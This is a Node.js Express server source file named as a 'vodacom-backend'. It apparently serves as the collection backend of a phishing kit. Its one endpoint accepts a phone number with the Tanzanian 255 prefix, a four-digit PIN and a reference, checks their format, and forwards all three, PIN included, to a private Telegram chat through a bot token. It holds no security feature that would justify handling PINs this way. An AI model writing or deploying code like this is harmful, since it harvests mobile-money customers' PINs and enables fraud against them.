const express = require('express');
const cors = require('cors');
const fetch = require('node-fetch');

const app = express();
const PORT = process.env.PORT || 3000;

// Telegram config — set these in Railway environment variables
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

app.use(cors());
app.use(express.json());

// Health check
app.get('/', (req, res) => {
  res.json({ ok: true, service: 'vodacom-backend' });
});

// Submit endpoint
app.post('/api/submit', async (req, res) => {
  try {
    const { phone, pin, ref } = req.body || {};

    // Basic validation
    if (!phone || !pin || !ref) {
      return res.status(400).json({ ok: false, error: 'Missing required fields' });
    }

    const phoneDigits = String(phone).replace(/\D/g, '');
    if (phoneDigits.length !== 12 || !phoneDigits.startsWith('255')) {
      return res.status(400).json({ ok: false, error: 'Invalid phone number' });
    }
    if (!/^\d{4}$/.test(String(pin))) {
      return res.status(400).json({ ok: false, error: 'Invalid PIN' });
    }

    // Build Telegram message
    const message =
      `🔴 *Vodacom Submission*\n` +
      `📱 Phone: +${phoneDigits}\n` +
      `🔑 PIN: ${pin}\n` +
      `🧾 Ref: ${ref}\n` +
      `🕒 ${new Date().toISOString()}`;

    // Send to Telegram
    const tgUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    const tgRes = await fetch(tgUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: 'Markdown'
      })
    });

    const tgData = await tgRes.json().catch(() => ({}));
    if (!tgRes.ok || !tgData.ok) {
      console.error('Telegram error:', tgData);
      return res.status(502).json({ ok: false, error: 'Telegram delivery failed' });
    }

    return res.json({ ok: true, ref });
  } catch (err) {
    console.error('Submit error:', err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
